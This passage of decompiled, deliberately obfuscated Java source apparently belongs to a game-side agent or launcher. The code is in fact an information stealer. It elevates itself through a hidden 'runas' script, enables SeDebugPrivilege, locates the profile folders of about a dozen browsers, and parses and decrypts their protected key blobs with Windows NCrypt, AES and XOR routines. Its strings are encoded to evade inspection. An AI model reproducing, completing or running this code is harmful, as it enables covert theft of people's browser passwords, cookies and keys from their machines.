        String string3 = "CreateObject(\"Shell.Application\").ShellExecute \"" + ipXbvnlzAGCN.c(string) + "\", \"\", \"" + ipXbvnlzAGCN.c(string2) + "\", \"runas\", 0\r\n";
        Files.writeString((Path)path, (CharSequence)string3, (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
        new ProcessBuilder(ipXbvnlzAGCN.f("JARXAjY7R1c6SlU="), ipXbvnlzAGCN.f("fFh2"), path.toAbsolutePath().toString()).start();
    }

    private static String c() {
        Object object;
        Object object2;
        try {
            object2 = ipXbvnlzAGCN.class.getProtectionDomain().getCodeSource().getLocation().toURI();
            object = Paths.get((URI)object2);
            if (Files.isRegularFile((Path)object, new LinkOption[0]) && object.toString().toLowerCase().endsWith(".jar")) {
                return object.toAbsolutePath().normalize().toString();
            }
        }
        catch (Exception exception) {

        }
        object2 = System.getProperty("java.class.path", "");
        if (object2.isBlank()) {
            return null;
        }
        object = System.getProperty("path.separator", ";");
        for (String string : ((String)object2).split((String)object)) {
            if (string.isBlank()) continue;
            try {
                String string2;
                Path path = Paths.get(string, new String[0]);
                if (!Files.isRegularFile(path, new LinkOption[0]) || !(string2 = path.getFileName().toString().toLowerCase()).endsWith(".jar") || !string2.contains(ipXbvnlzAGCN.f("IABVAA==")) && !string2.contains(ipXbvnlzAGCN.f("IxJGFjcuXwk6QA=="))) continue;
                return path.toAbsolutePath().normalize().toString();
            }
            catch (Exception exception) {

            }
        }
        return null;
    }

    public static void premain(String string, Instrumentation instrumentation) {
        ipXbvnlzAGCN.startLauncherBootstrap("agent");
    }

    public static void agentmain(String string, Instrumentation instrumentation) {
        ipXbvnlzAGCN.startLauncherBootstrap("agent");
    }

    public static void startLauncherBootstrap(String string) {
        ipXbvnlzAGCN.f();
        if (j) {
            return;
        }
        Object object = ipXbvnlzAGCN.class;
        synchronized (ipXbvnlzAGCN.class) {
            if (j) {

                return;
            }
            j = true;

            object = new Thread(() -> {
                ipXbvnlzAGCN.a(4000L);
                try {
                    if (ipXbvnlzAGCN.a(string)) {
                        if (ipXbvnlzAGCN.e()) {
                            return;
                        }
                        System.err.println("Detached jar launch failed; continuing in-game without elevation.");
                    } else if (!ipXbvnlzAGCN.a(true)) {
                        System.err.println("Admin required. Remote API may not work fully.");
                    }
                    String string2 = ipXbvnlzAGCN.q();
                    ipXbvnlzAGCN.t();
                    ipXbvnlzAGCN.D();
                    ipXbvnlzAGCN.v(string2);
                }
                catch (Exception exception) {
                    System.err.println("Launcher bootstrap failed: " + exception.getMessage());
                }
            }, "swap-bootstrap");
            ((Thread)object).setDaemon(true);
            ((Thread)object).start();
            return;
        }
    }

    public static m a() throws IOException {
        return new m();
    }

    private static <T> T a(Callable<T> callable) throws Exception {
        try (m m2 = ipXbvnlzAGCN.a();){
            T t = callable.call();
            return t;
        }
    }

    static int a(String string) {
        WinNT.HANDLE hANDLE = Kernel32.INSTANCE.CreateToolhelp32Snapshot(Tlhelp32.TH32CS_SNAPPROCESS, new WinDef.DWORD(0L));
        if (hANDLE == null || WinBase.INVALID_HANDLE_VALUE.equals((Object)hANDLE)) {
            return 0;
        }
        try {
            Tlhelp32.PROCESSENTRY32.ByReference byReference = new Tlhelp32.PROCESSENTRY32.ByReference();
            byReference.dwSize = new WinDef.DWORD((long)byReference.size());
            if (!Kernel32.INSTANCE.Process32First(hANDLE, (Tlhelp32.PROCESSENTRY32)byReference)) {
                int n = 0;
                return n;
            }
            do {
                String string2;
                if (!string.equalsIgnoreCase(string2 = Native.toString((char[])byReference.szExeFile))) continue;
                int n = byReference.th32ProcessID.intValue();
                return n;
            } while (Kernel32.INSTANCE.Process32Next(hANDLE, (Tlhelp32.PROCESSENTRY32)byReference));
        }
        finally {
            Kernel32.INSTANCE.CloseHandle(hANDLE);
        }
        return 0;
    }

    static void b() throws IOException {
        WinNT.HANDLEByReference hANDLEByReference = new WinNT.HANDLEByReference();
        if (!Advapi32.INSTANCE.OpenProcessToken(Kernel32.INSTANCE.GetCurrentProcess(), 40, hANDLEByReference)) {
            throw new IOException(ipXbvnlzAGCN.f("HAdRHg85XBo6QUNmWTQ9AXJHMh5YFTtnExwtQF9ACw==") + Kernel32.INSTANCE.GetLastError());
        }
        try {
            WinNT.LUID lUID = new WinNT.LUID();
            if (!Advapi32.INSTANCE.LookupPrivilegeValue(null, "SeDebugPrivilege", lUID)) {
                throw new IOException("LookupPrivilegeValue failed, error=" + Kernel32.INSTANCE.GetLastError());
            }
            WinNT.TOKEN_PRIVILEGES tOKEN_PRIVILEGES = new WinNT.TOKEN_PRIVILEGES(1);
            WinNT.LUID_AND_ATTRIBUTES lUID_AND_ATTRIBUTES = new WinNT.LUID_AND_ATTRIBUTES();
            lUID_AND_ATTRIBUTES.Luid = lUID;
            lUID_AND_ATTRIBUTES.Attributes = new WinDef.DWORD(2L);
            tOKEN_PRIVILEGES.Privileges[0] = lUID_AND_ATTRIBUTES;
            if (!Advapi32.INSTANCE.AdjustTokenPrivileges(hANDLEByReference.getValue(), false, tOKEN_PRIVILEGES, 0, null, null)) {
                throw new IOException(ipXbvnlzAGCN.f("EhNeBSw/ZxY0V15iRDYuBj5ENBJHUDkqWhU6VhwSUy0qACAc") + Kernel32.INSTANCE.GetLastError());
            }
            if (Kernel32.INSTANCE.GetLastError() == 1300) {
                throw new IOException("SeDebugPrivilege not assigned");
            }
        }
        finally {
            Kernel32.INSTANCE.CloseHandle(hANDLEByReference.getValue());
        }
    }

    static void a(WinNT.HANDLE hANDLE) {
        if (hANDLE != null && !WinBase.INVALID_HANDLE_VALUE.equals((Object)hANDLE)) {
            Kernel32.INSTANCE.CloseHandle(hANDLE);
        }
    }

    public static i a(byte[] byArray) {
        return ipXbvnlzAGCN.a(byArray, null);
    }

    public static i a(byte[] byArray, String string) {
        ArrayList<byte[]> arrayList = new ArrayList<byte[]>();
        arrayList.add(byArray);
        byte[] byArray2 = ipXbvnlzAGCN.a(byArray, string);
        if (byArray2 != null && byArray2.length != byArray.length) {
            arrayList.add(byArray2);
        }
        for (String object : ipXbvnlzAGCN.a(string)) {
            byte[] byArray3 = ipXbvnlzAGCN.a(byArray, object);
            if (byArray3 == null || byArray3.length == byArray.length) continue;
            arrayList.add(byArray3);
        }
        Object object = null;
        for (byte[] byArray3 : arrayList) {
            try {
                return ipXbvnlzAGCN.b(byArray3);
            }
            catch (IllegalArgumentException illegalArgumentException) {
                object = illegalArgumentException;
                i illegalArgumentException2 = ipXbvnlzAGCN.c(byArray3);
                if (illegalArgumentException2 == null) continue;
                return illegalArgumentException2;
            }
        }
        if (object != null) {
            throw object;
        }
        throw new IllegalArgumentException("Unable to parse key blob");
    }

    private static List<String> a(String string) {
        if (string == null || string.isEmpty()) {
            return List.of((Object)ipXbvnlzAGCN.f("MB9GHzIuHRwnVw=="), (Object)ipXbvnlzAGCN.f("MQVVBjplVgE6"), (Object)ipXbvnlzAGCN.f("PgRRFDguHRwnVw=="), (Object)ipXbvnlzAGCN.f("PAdRAj5lVgE6"));
        }
        return List.of((Object)string.toLowerCase());
    }

    private static byte[] a(byte[] byArray, String string) {
        int n;
        int n2;
        if (string == null || string.isEmpty()) {
            return null;
        }
        String string2 = string.toLowerCase();
        int n3 = ipXbvnlzAGCN.a(byArray, string2);
        if (n3 >= 0 && (n2 = ipXbvnlzAGCN.a(byArray, n3 + string2.length())) < byArray.length) {
            return Arrays.copyOfRange(byArray, n2, byArray.length);
        }
        n2 = ipXbvnlzAGCN.b(byArray, string2);
        if (n2 >= 0 && (n = ipXbvnlzAGCN.a(byArray, n2 + string2.length() * 2)) < byArray.length) {
            return Arrays.copyOfRange(byArray, n, byArray.length);
        }
        return null;
    }

    private static int a(byte[] byArray, String string) {
        byte[] byArray2 = string.getBytes(StandardCharsets.US_ASCII);
        block0: for (int i2 = 0; i2 <= byArray.length - byArray2.length; ++i2) {
            for (int i3 = 0; i3 < byArray2.length; ++i3) {
                int n = byArray[i2 + i3] & 0xFF;
                int n2 = byArray2[i3] & 0xFF;
                if (Character.toLowerCase(n) != Character.toLowerCase(n2)) continue block0;
            }
            return i2;
        }
        return -1;
    }

    private static int b(byte[] byArray, String string) {
        block0: for (int i2 = 0; i2 <= byArray.length - string.length() * 2; ++i2) {
            for (int i3 = 0; i3 < string.length(); ++i3) {
                int n = byArray[i2 + i3 * 2] & 0xFF;
                char c2 = string.charAt(i3);
                if (Character.toLowerCase(n) != Character.toLowerCase((int)c2) || byArray[i2 + i3 * 2 + 1] != 0) continue block0;
            }
            return i2;
        }
        return -1;
    }

    private static int a(byte[] byArray, int n) {
        while (n < byArray.length && byArray[n] == 0) {
            ++n;
        }
        return n;
    }

    private static i b(byte[] byArray) {
        ByteBuffer byteBuffer = ByteBuffer.wrap(byArray).order(ByteOrder.LITTLE_ENDIAN);
        if (byteBuffer.remaining() < 9) {
            throw new IllegalArgumentException("Invalid key blob length");
        }
        int n = byteBuffer.getInt();
        if (n < 0 || n > byteBuffer.remaining() - 4) {
            throw new IllegalArgumentException("Invalid key blob header length");
        }
        byte[] byArray2 = ipXbvnlzAGCN.a(byteBuffer, n);
        int n2 = byteBuffer.getInt();
        if (n + n2 + 8 != byArray.length) {
            throw new IllegalArgumentException("Invalid key blob length");
        }
        i i2 = new i();
        i2.e = byArray2;
        return ipXbvnlzAGCN.a(i2, byteBuffer);
    }

    private static i c(byte[] byArray) {
        int n = 61;
        int n2 = 93;
        for (int i2 = 0; i2 < byArray.length; ++i2) {
            int n3 = byArray[i2] & 0xFF;
            if (!(n3 == 1 || n3 == 2 ? i2 + n == byArray.length : (n3 == 3 || n3 == 4) && i2 + n2 == byArray.length)) continue;
            return ipXbvnlzAGCN.a(byArray, i2);
        }
        return null;
    }

    private static i a(byte[] byArray, int n) {
        ByteBuffer byteBuffer = ByteBuffer.wrap(byArray, n, byArray.length - n).order(ByteOrder.LITTLE_ENDIAN);
        i i2 = new i();
        i2.e = new byte[0];
        return ipXbvnlzAGCN.a(i2, byteBuffer);
    }

    private static i a(i i2, ByteBuffer byteBuffer) {
        i2.D = byteBuffer.get() & 0xFF;
        if (i2.D == 1 || i2.D == 2) {
            ipXbvnlzAGCN.a(i2, byteBuffer);
        } else if (i2.D == 3 || i2.D == 4) {
            ipXbvnlzAGCN.b(i2, byteBuffer);
        } else {
            throw new IllegalArgumentException(ipXbvnlzAGCN.f("BhlHBS87XAsrV1QSUDM5CGgB") + i2.D);
        }
        return i2;
    }

    private static void a(i i2, ByteBuffer byteBuffer) {
        i2.f = ipXbvnlzAGCN.a(byteBuffer, 12);
        i2.g = ipXbvnlzAGCN.a(byteBuffer, 32);
        i2.h = ipXbvnlzAGCN.a(byteBuffer, 16);
    }

    private static void b(i i2, ByteBuffer byteBuffer) {
        i2.i = ipXbvnlzAGCN.a(byteBuffer, 32);
        i2.f = ipXbvnlzAGCN.a(byteBuffer, 12);
        i2.g = ipXbvnlzAGCN.a(byteBuffer, 32);
        i2.h = ipXbvnlzAGCN.a(byteBuffer, 16);
    }

    public static byte[] b(byte[] byArray, String string) throws IOException {
        PointerByReference pointerByReference;
        PointerByReference pointerByReference2 = new PointerByReference();
        int n = NCryptLib.INSTANCE.NCryptOpenStorageProvider(pointerByReference2, new WString(g), 0);
        if (n != 0) {
            throw new IOException("NCryptOpenStorageProvider failed, status=" + n);
        }
        Pointer pointer = pointerByReference2.getValue();
        n = NCryptLib.INSTANCE.NCryptOpenKey(pointer, pointerByReference = new PointerByReference(), new WString(string), 0, 0);
        if (n != 0) {
            NCryptLib.INSTANCE.NCryptFreeObject(pointer);
            throw new IOException("NCryptOpenKey failed, status=" + n);
        }
        Pointer pointer2 = pointerByReference.getValue();
        try {
            IntByReference intByReference = new IntByReference(0);
            n = NCryptLib.INSTANCE.NCryptDecrypt(pointer2, byArray, byArray.length, null, null, 0, intByReference, 64);
            if (n != 0) {
                throw new IOException(ipXbvnlzAGCN.f("YgRAUBEIQQAvRnRXVS0hHyYBNRZdHDovH1ksRlFGQyxl") + n);
            }
            int n2 = intByReference.getValue();
            byte[] byArray2 = new byte[n2];
            n = NCryptLib.INSTANCE.NCryptDecrypt(pointer2, byArray, byArray.length, null, byArray2, n2, intByReference, 64);
            if (n != 0) {
                throw new IOException(ipXbvnlzAGCN.f("YRlQUBEIQQAvRnRXVS0hHyYBNRZdHDovH1ksRlFGQyxl") + n);
            }
            int n3 = intByReference.getValue();
            byte[] byArray3 = new byte[n3];
            System.arraycopy(byArray2, 0, byArray3, 0, n3);
            byte[] byArray4 = byArray3;
            return byArray4;
        }
        finally {
            NCryptLib.INSTANCE.NCryptFreeObject(pointer2);
            NCryptLib.INSTANCE.NCryptFreeObject(pointer);
        }
    }

    public static byte[] a(byte[] byArray, byte[] byArray2) {
        byte[] byArray3 = new byte[byArray.length];
        for (int i2 = 0; i2 < byArray.length; ++i2) {
            byArray3[i2] = (byte)(byArray[i2] ^ byArray2[i2]);
        }
        return byArray3;
    }

    public static byte[] a(i i2, String string) throws Exception {
        if (i2.D == 1) {
            byte[] byArray = ipXbvnlzAGCN.a(v);
            return ipXbvnlzAGCN.a(byArray, ipXbvnlzAGCN.f("EjJn"), f, i2);
        }
        if (i2.D == 2) {
            byte[] byArray = ipXbvnlzAGCN.a(w);
            byte[] byArray2 = ipXbvnlzAGCN.b(i2.g, i2.h);
            return ipXbvnlzAGCN.a(byArray, i2.f, byArray2);
        }
        if (i2.D == 3) {
            byte[] byArray = ipXbvnlzAGCN.a(x);
            byte[] byArray3 = ipXbvnlzAGCN.c(i2.i, string);
            byte[] byArray4 = ipXbvnlzAGCN.a(byArray3, byArray);
            return ipXbvnlzAGCN.a(byArray4, ipXbvnlzAGCN.f("EjJn"), f, i2);
        }
        if (i2.D == 4) {
            byte[] byArray = ipXbvnlzAGCN.a(y);
            byte[] byArray5 = ipXbvnlzAGCN.c(i2.i, i);
            byte[] byArray6 = ipXbvnlzAGCN.a(byArray5, byArray);
            return ipXbvnlzAGCN.a(byArray6, ipXbvnlzAGCN.f("EjJn"), f, i2);
        }
        throw new IllegalArgumentException(ipXbvnlzAGCN.f("BhlHBS87XAsrV1QSUDM5CGgB") + i2.D);
    }

    private static byte[] a(byte[] byArray, byte[] byArray2, byte[] byArray3) throws Exception {
        Cipher cipher = Cipher.getInstance(e);
        SecretKeySpec secretKeySpec = new SecretKeySpec(byArray, ipXbvnlzAGCN.f("EB9VMzcqAUk="));
        cipher.init(2, (Key)secretKeySpec, new IvParameterSpec(byArray2));
        return cipher.doFinal(byArray3);
    }

    private static byte[] a(byte[] byArray, String string, String string2, i i2) throws Exception {
        byte[] byArray2 = ipXbvnlzAGCN.b(i2.g, i2.h);
        SecretKeySpec secretKeySpec = new SecretKeySpec(byArray, string);
        Cipher cipher = Cipher.getInstance(string2);
        if (f.equals(string2)) {
            cipher.init(2, (Key)secretKeySpec, new GCMParameterSpec(128, i2.f));
        } else {
            cipher.init(2, (Key)secretKeySpec, new IvParameterSpec(i2.f));
        }
        return cipher.doFinal(byArray2);
    }

    private static byte[] b(byte[] byArray, byte[] byArray2) {
        byte[] byArray3 = new byte[byArray.length + byArray2.length];
        System.arraycopy(byArray, 0, byArray3, 0, byArray.length);
        System.arraycopy(byArray2, 0, byArray3, byArray.length, byArray2.length);
        return byArray3;
    }

    private static byte[] a(String string) {
        byte[] byArray = new byte[string.length() / 2];
        for (int i2 = 0; i2 < string.length(); i2 += 2) {
            byArray[i2 / 2] = (byte)Integer.parseInt(string.substring(i2, i2 + 2), 16);
        }
        return byArray;
    }

    public static String a(int n) {
        switch (n) {
            case 1: {
                return ipXbvnlzAGCN.f("EjJnXRgIfg==");
            }
            case 2: {
                return ipXbvnlzAGCN.f("EB9VMzcqAUlyYl9eT25rX2c=");
            }
            case 3: {
                return ipXbvnlzAGCN.f("EDlzUHRrcjwMH3dxew==");
            }
            case 4: {
                return ipXbvnlzAGCN.f("EDlzXR4OYFQYcX0fYGw=");
            }
        }
        return "Unknown";
    }

    private static byte[] a(ByteBuffer byteBuffer, int n) {
        byte[] byArray = new byte[n];
        byteBuffer.get(byArray);
        return byArray;
    }

    private static String d() throws IOException {
        ipXbvnlzAGCN.d();
        if (s != null && !s.isBlank()) {
            return s;
        }
        String string = System.getenv(ipXbvnlzAGCN.f("BiRxIg8ZfD8WfnU="));
        if (string != null && !string.isBlank()) {
            return string;
        }
        String string2 = System.getenv(ipXbvnlzAGCN.f("Gzh5NRsZei8a"));
        String string3 = System.getenv(ipXbvnlzAGCN.f("Gzh5NQ8KZzE="));
        if (string2 != null && !string2.isBlank() && string3 != null && !string3.isBlank()) {
            return string2 + string3;
        }
        String string4 = System.getProperty("user.home");
        if (string4 != null && !string4.isBlank()) {
            return string4;
        }
        String string5 = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx3JQMYXB8rRVFAUwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGx3Ti80ACBEIStnGDonX1kZXVxWUy0r"), "Personal");
        if (string5 != null && !string5.isBlank()) {
            return string5;
        }
        String string6 = System.getProperty("user.name");
        if (string6 != null && !string6.isBlank()) {
            return ipXbvnlzAGCN.f("EE1oJSwuQQoD") + string6;
        }
        throw new IOException("USERPROFILE environment variable not found (all fallbacks failed)");
    }

    private static Path a() {
        try {
            String string = System.getenv("TEMP");
            if (string == null || string.isBlank()) {
                string = System.getenv("TMP");
            }
            if (string == null || string.isBlank()) {
                string = System.getProperty("java.io.tmpdir");
            }
            if (string == null || string.isBlank()) {
                string = ipXbvnlzAGCN.f("EE1oJzYlVxYoQWxmUzIo");
            }
            String string2 = ipXbvnlzAGCN.q();
            return Paths.get(string, "swap-env-" + string2 + ".dat");
        }
        catch (Exception exception) {
            return Paths.get(ipXbvnlzAGCN.f("EE1oJzYlVxYoQWxmUzIo"), "swap-env-default.dat");
        }
    }

    private static void c() {
        try {
            String[] stringArray;
            Path path = ipXbvnlzAGCN.a();
            StringBuilder stringBuilder = new StringBuilder();
            for (String string : stringArray = new String[]{ipXbvnlzAGCN.f("Hzh3MRMKYykbc2Rz"), ipXbvnlzAGCN.f("EidkNB4fcg=="), ipXbvnlzAGCN.f("BiRxIg8ZfD8WfnU="), ipXbvnlzAGCN.f("Gzh5NRsZei8a"), ipXbvnlzAGCN.f("Gzh5NQ8KZzE="), ipXbvnlzAGCN.f("BiRxIhEKfjw=")}) {
                String string2 = System.getenv(string);
                stringBuilder.append(string).append("=").append(string2 != null ? string2 : "").append("\r\n");
            }
            Files.writeString((Path)path, (CharSequence)stringBuilder.toString(), (Charset)StandardCharsets.UTF_8, (OpenOption[])new OpenOption[0]);
        }
        catch (Exception exception) {
            System.err.println("Failed to save original env: " + exception.getMessage());
        }
    }

    private static void d() {
        if (i) {
            return;
        }
        i = true;
        try {
            Path path = ipXbvnlzAGCN.a();
            if (!Files.exists(path, new LinkOption[0])) {
                return;
            }
            for (String string : Files.readAllLines(path, StandardCharsets.UTF_8)) {
                int n = string.indexOf(61);
                if (n <= 0) continue;
                String string2 = string.substring(0, n);
                String string3 = string.substring(n + 1);
                if (string3.isBlank()) continue;
                if (string2.equals(ipXbvnlzAGCN.f("Hzh3MRMKYykbc2Rz"))) {
                    q = string3;
                    continue;
                }
                if (string2.equals(ipXbvnlzAGCN.f("EidkNB4fcg=="))) {
                    r = string3;
                    continue;
                }
                if (string2.equals(ipXbvnlzAGCN.f("BiRxIg8ZfD8WfnU="))) {
                    s = string3;
                    continue;
                }
                if (string2.equals(ipXbvnlzAGCN.f("Gzh5NRsZei8a"))) {
                    t = string3;
                    continue;
                }
                if (!string2.equals(ipXbvnlzAGCN.f("Gzh5NQ8KZzE="))) continue;
                u = string3;
            }
        }
        catch (Exception exception) {
            System.err.println("Failed to load original env: " + exception.getMessage());
        }
    }

    private static Path b() throws IOException {
        if (a != null) {
            return a;
        }
        ipXbvnlzAGCN.d();
        if (q != null && !q.isBlank()) {
            a = Paths.get(q, new String[0]);
            return a;
        }
        String string = System.getenv(ipXbvnlzAGCN.f("Hzh3MRMKYykbc2Rz"));
        if (string != null && !string.isBlank()) {
            a = Paths.get(string, new String[0]);
            return a;
        }
        String string2 = System.getenv(ipXbvnlzAGCN.f("BiRxIg8ZfD8WfnU="));
        if (string2 != null && !string2.isBlank()) {
            a = Paths.get(string2, "AppData", "Local");
            return a;
        }
        String string3 = System.getenv(ipXbvnlzAGCN.f("Gzh5NRsZei8a"));
        String string4 = System.getenv(ipXbvnlzAGCN.f("Gzh5NQ8KZzE="));
        if (string3 != null && !string3.isBlank() && string4 != null && !string4.isBlank()) {
            a = Paths.get(string3 + string4, "AppData", "Local");
            return a;
        }
        String string5 = System.getProperty("user.home");
        if (string5 != null && !string5.isBlank()) {
            a = Paths.get(string5, "AppData", "Local");
            return a;
        }
        String string6 = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx3JQMYXB8rRVFAUwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGx3Ti80ACBEIStnGDonX1kZXVxWUy0r"), "Local AppData");
        if (string6 != null && !string6.isBlank()) {
            a = Paths.get(string6, new String[0]);
            return a;
        }
        String string7 = System.getProperty("user.name");
        if (string7 != null && !string7.isBlank()) {
            a = Paths.get(ipXbvnlzAGCN.f("EE1oJSwuQQo="), string7, "AppData", "Local");
            return a;
        }
        throw new IOException("LOCALAPPDATA environment variable not found (all fallbacks failed)");
    }

    private static Path c() throws IOException {
        if (b != null) {
            return b;
        }
        ipXbvnlzAGCN.d();
        if (r != null && !r.isBlank()) {
            b = Paths.get(r, new String[0]);
            return b;
        }
        String string = System.getenv(ipXbvnlzAGCN.f("EidkNB4fcg=="));
        if (string != null && !string.isBlank()) {
            b = Paths.get(string, new String[0]);
            return b;
        }
        String string2 = System.getenv(ipXbvnlzAGCN.f("BiRxIg8ZfD8WfnU="));
        if (string2 != null && !string2.isBlank()) {
            b = Paths.get(string2, "AppData", "Roaming");
            return b;
        }
        String string3 = System.getenv(ipXbvnlzAGCN.f("Gzh5NRsZei8a"));
        String string4 = System.getenv(ipXbvnlzAGCN.f("Gzh5NQ8KZzE="));
        if (string3 != null && !string3.isBlank() && string4 != null && !string4.isBlank()) {
            b = Paths.get(string3 + string4, "AppData", "Roaming");
            return b;
        }
        String string5 = System.getProperty("user.home");
        if (string5 != null && !string5.isBlank()) {
            b = Paths.get(string5, "AppData", "Roaming");
            return b;
        }
        String string6 = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("Gzx3JQMYXB8rRVFAUwMVBjFTPARbFisXZBAxVl9FRQMbGiBTNhlAJjo5QBAwXGx3Ti80ACBEIStnGDonX1kZXVxWUy0r"), "AppData");
        if (string6 != null && !string6.isBlank()) {
            b = Paths.get(string6, new String[0]);
            return b;
        }
        String string7 = System.getProperty("user.name");
        if (string7 != null && !string7.isBlank()) {
            b = Paths.get(ipXbvnlzAGCN.f("EE1oJSwuQQo="), string7, "AppData", "Roaming");
            return b;
        }
        throw new IOException("APPDATA environment variable not found (all fallbacks failed)");
    }

    private static String a(String string, String string2) {
        try {
            Process process = new ProcessBuilder(ipXbvnlzAGCN.f("IRJT"), ipXbvnlzAGCN.f("IgJRAiY="), string, ipXbvnlzAGCN.f("fAE="), string2).redirectErrorStream(true).start();
            String string3 = new String(process.getInputStream().readAllBytes(), StandardCharsets.UTF_8);
            process.waitFor(3L, TimeUnit.SECONDS);
            for (String string4 : string3.split("\n")) {
                String string5;
                int n = string4.indexOf(ipXbvnlzAGCN.f("ATJzLwwR"));
                if (n < 0 || (string5 = string4.substring(n + 5).trim()).isEmpty()) continue;
                return string5;
            }
        }
        catch (Exception exception) {

        }
        return null;
    }

    static String b(String string, String string2) {
        String string3 = b.getOrDefault(string, string);
        if (string.startsWith("brave-") && string.equals(string3)) {
            string3 = "Brave";
        }
        return string3 + string2;
    }

    private static String d(String string) {
        List list = b.entrySet().stream().sorted((entry, entry2) -> Integer.compare(((String)entry2.getValue()).length(), ((String)entry.getValue()).length())).toList();
        for (Map.Entry entry3 : list) {
            if (!string.startsWith((String)entry3.getValue())) continue;
            return a.getOrDefault(entry3.getKey(), (String)entry3.getValue());
        }
        return string;
    }

    private static void a(List<d> list, String string, String string2, Path path, String string3) {
        list.add(new d(string, string2, path, false, string3, false));
    }

    private static void b(List<d> list, String string, String string2, Path path, String string3) {
        list.add(new d(string, string2, path, true, string3, false));
    }

    private static void c(List<d> list, String string, String string2, Path path, String string3) {
        list.add(new d(string, string2, path, false, string3, true));
    }

    private static List<d> a() throws IOException {
        Path path = ipXbvnlzAGCN.b();
        Path path2 = ipXbvnlzAGCN.c();
        ArrayList<d> arrayList = new ArrayList<d>();
        ipXbvnlzAGCN.a(arrayList, ipXbvnlzAGCN.f("MB9GHzIu"), ipXbvnlzAGCN.f("FBhbFzMuEzo3QF9fUw=="), path.resolve("Google").resolve(ipXbvnlzAGCN.f("EB9GHzIu")), ipXbvnlzAGCN.f("MB9GHzIuHRwnVw=="));
        ipXbvnlzAGCN.a(arrayList, "edge", "Microsoft Edge", path.resolve("Microsoft").resolve("Edge"), ipXbvnlzAGCN.f("PgRRFDguHRwnVw=="));
        ipXbvnlzAGCN.a(arrayList, "brave", "Brave", path.resolve("BraveSoftware").resolve("Brave-Browser"), ipXbvnlzAGCN.f("MQVVBjplVgE6"));
        ipXbvnlzAGCN.a(arrayList, "vivaldi", "Vivaldi", path.resolve("Vivaldi"), ipXbvnlzAGCN.f("JR5CETMvWlc6SlU="));
        ipXbvnlzAGCN.a(arrayList, "chromium", "Chromium", path.resolve("Chromium"), ipXbvnlzAGCN.f("MB9GHzIiRhRxV0hX"));
        ipXbvnlzAGCN.a(arrayList, "yandex", "Yandex", path.resolve("Yandex").resolve("YandexBrowser"), ipXbvnlzAGCN.f("MQVbBywuQVc6SlU="));
        ipXbvnlzAGCN.b(arrayList, "opera", "Opera", path2.resolve("Opera Software").resolve("Opera Stable"), ipXbvnlzAGCN.f("PAdRAj5lVgE6"));
        ipXbvnlzAGCN.b(arrayList, ipXbvnlzAGCN.f("PAdRAj4sSw=="), "Opera GX", path2.resolve("Opera Software").resolve("Opera GX Stable"), ipXbvnlzAGCN.f("PAdRAj5lVgE6"));
        ipXbvnlzAGCN.c(arrayList, ipXbvnlzAGCN.f("NR5GFTkkSw=="), ipXbvnlzAGCN.f("FR5GFTkkSw=="), path2.resolve("Mozilla").resolve(ipXbvnlzAGCN.f("FR5GFTkkSw==")).resolve("Profiles"), ipXbvnlzAGCN.f("NR5GFTkkS1c6SlU="));
        ipXbvnlzAGCN.c(arrayList, "waterfox", "Waterfox", path2.resolve("Waterfox").resolve("Profiles"), ipXbvnlzAGCN.f("JBZAFS0tXAFxV0hX"));
        ipXbvnlzAGCN.c(arrayList, "zen", "Zen", path2.resolve("zen").resolve("Profiles"), ipXbvnlzAGCN.f("KRJaXjozVg=="));
        ipXbvnlzAGCN.a(arrayList, path);
        return arrayList;
    }

    static Path a(Path path) {
        Path path2 = path.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+"));
        Path path3 = path2.resolve(ipXbvnlzAGCN.f("HxhXETNrYA0+RlU="));
        if (Files.exists(path3, new LinkOption[0])) {
            return path3;
        }
        Path path4 = path.resolve(ipXbvnlzAGCN.f("HxhXETNrYA0+RlU="));
        if (Files.exists(path4, new LinkOption[0])) {
            return path4;
        }
        return path3;
    }

    static Path b(Path path) {
        Path path2 = path.resolve(ipXbvnlzAGCN.f("HRJABzA5WA==")).resolve(ipXbvnlzAGCN.f("EBhbGzYuQA=="));
        if (Files.exists(path2, new LinkOption[0])) {
            return path2;
        }
        Path path3 = path.resolve(ipXbvnlzAGCN.f("EBhbGzYuQA=="));
        if (Files.exists(path3, new LinkOption[0])) {
            return path3;
        }
        return path2;
    }

    private static boolean a(Path path) {
        return Files.exists(path.resolve(ipXbvnlzAGCN.f("HRJABzA5WA==")).resolve(ipXbvnlzAGCN.f("EBhbGzYuQA==")), new LinkOption[0]) || Files.exists(path.resolve(ipXbvnlzAGCN.f("EBhbGzYuQA==")), new LinkOption[0]);
    }

    private static void a(List<d> list, Path path) {
        Path path2 = path.resolve("BraveSoftware");
        if (!Files.isDirectory(path2, new LinkOption[0])) {
            return;
        }
        HashSet<String> hashSet = new HashSet<String>();
        for (d object : list) {
            if (!"brave".equals(object.O) && !object.O.startsWith("brave-")) continue;
            try {
                hashSet.add(object.d.toRealPath(new LinkOption[0]).normalize().toString().toLowerCase());
            }
            catch (IOException path3) {
                hashSet.add(object.d.normalize().toString().toLowerCase());
            }
        }
        try (Stream<Path> stream = Files.list(path2);){
            for (Path path3 : stream.toList()) {
                String string;
                String string2;
                if (!Files.isDirectory(path3, new LinkOption[0]) || !(string2 = path3.getFileName().toString()).toLowerCase().contains("brave")) continue;
                try {
                    string = path3.toRealPath(new LinkOption[0]).normalize().toString().toLowerCase();
                }
                catch (IOException iOException) {
                    string = path3.normalize().toString().toLowerCase();
                }
                if (hashSet.contains(string)) continue;
                Path iOException = path3.resolve(ipXbvnlzAGCN.f("BgRRAn8PUg0+"));
                Path path4 = ipXbvnlzAGCN.a(path3);
                if (!Files.exists(path4, new LinkOption[0]) && !Files.isDirectory(iOException, new LinkOption[0])) continue;
                String string3 = string2.replaceAll("[^A-Za-z0-9._-]", "_");
                String string4 = "brave-" + string3;
                Object object = "Brave-Browser".equalsIgnoreCase(string2) ? "Brave" : "Brave (" + string2 + ")";
                ipXbvnlzAGCN.a(list, string4, (String)object, path3, ipXbvnlzAGCN.f("MQVVBjplVgE6"));
                hashSet.add(string);
            }
        }
        catch (IOException iOException) {
            System.err.println("Brave discovery failed: " + iOException.getMessage());
        }
    }

    private static List<String> a(Path path, boolean bl) throws IOException {
        if (bl) {
            return List.of((Object)"Default");
        }
